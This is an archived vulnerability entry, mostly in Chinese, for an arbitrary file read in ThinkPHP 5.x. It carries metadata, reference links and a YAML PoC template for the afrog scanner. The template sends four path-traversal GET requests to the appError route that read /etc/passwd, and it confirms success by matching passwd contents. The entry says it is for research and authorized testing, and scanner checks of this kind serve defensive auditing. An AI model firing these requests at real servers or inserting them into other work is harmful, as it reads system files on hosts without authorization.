---
title: 'thinkphp-50x-arbitrary-file-read: Thinkphp 5.x Arbitrary file read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Thinkphp 5.x
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-50x-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/KKtKljFEhQ1URp4BM5Oar34wzYBKDXpUf9fxh_VVJ-CNWkLcCHn82TnZdOQzfocfMnQK9kP7F0eLgFrf8b_TTeucFcvQK1Q7AvgB
references:
- https://www.exploit-db.com/exploits/46150
- https://community.f5.com/kb/technicalarticles/thinkphp-5-x-remote-code-execution-vulnerability/283289
- https://www.tenable.com/plugins/was/112565
- https://github.com/AN5I/cve-2025-63888-exploit
- https://nvd.nist.gov/vuln/detail/cve-2018-20062
- https://hackerqwq.github.io/2020/11/10/THINKPHP-poc-collection/
- https://www.cnblogs.com/iamstudy/articles/thinkphp_5_x_rce_1.html
- https://www.exploit-db.com/exploits/45978
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
- https://blog.thinkphp.cn/869075
---

# thinkphp-50x-arbitrary-file-read: Thinkphp 5.x Arbitrary file read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KKtKljFEhQ1URp4BM5Oar34wzYBKDXpUf9fxh_VVJ-CNWkLcCHn82TnZdOQzfocfMnQK9kP7F0eLgFrf8b_TTeucFcvQK1Q7AvgB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Thinkphp 5.x
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TP5-Arbitrary-file-read

## PoC

```yaml
id: thinkphp-50x-arbitrary-file-read

info:
  name: Thinkphp 5.x Arbitrary file read
  author: momika233
  severity: high
  description: TP5-Arbitrary-file-read
  reference:
    - https://github.com/momika233

rules:
  r0:
    request:
      method: GET
      path: /?s=index/think\\Error/appError&errno=1&errstr=1&errline=1&errfile=../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /?s=admin/think\\Error/appError&errno=1&errstr=1&errline=1&errfile=../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r2:
    request:
      method: GET
      path: /?s=manage/think\\Error/appError&errno=1&errstr=1&errline=1&errfile=../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r3:
    request:
      method: GET
      path: /?s=api/think\\Error/appError&errno=1&errstr=1&errline=1&errfile=../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() || r1() || r2() || r3()
```

独立文件：[`pocs/2025/2025_thinkphp-50x-arbitrary-file-read-thinkphp-5-x-arbitrary-file-read.yaml`](../../pocs/2025/2025_thinkphp-50x-arbitrary-file-read-thinkphp-5-x-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-50x-arbitrary-file-read.yaml
- https://www.exploit-db.com/exploits/46150
- https://community.f5.com/kb/technicalarticles/thinkphp-5-x-remote-code-execution-vulnerability/283289
- https://www.tenable.com/plugins/was/112565
- https://github.com/AN5I/cve-2025-63888-exploit
- https://nvd.nist.gov/vuln/detail/cve-2018-20062
- https://hackerqwq.github.io/2020/11/10/THINKPHP-poc-collection/
- https://www.cnblogs.com/iamstudy/articles/thinkphp_5_x_rce_1.html
- https://www.exploit-db.com/exploits/45978
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
- https://blog.thinkphp.cn/869075
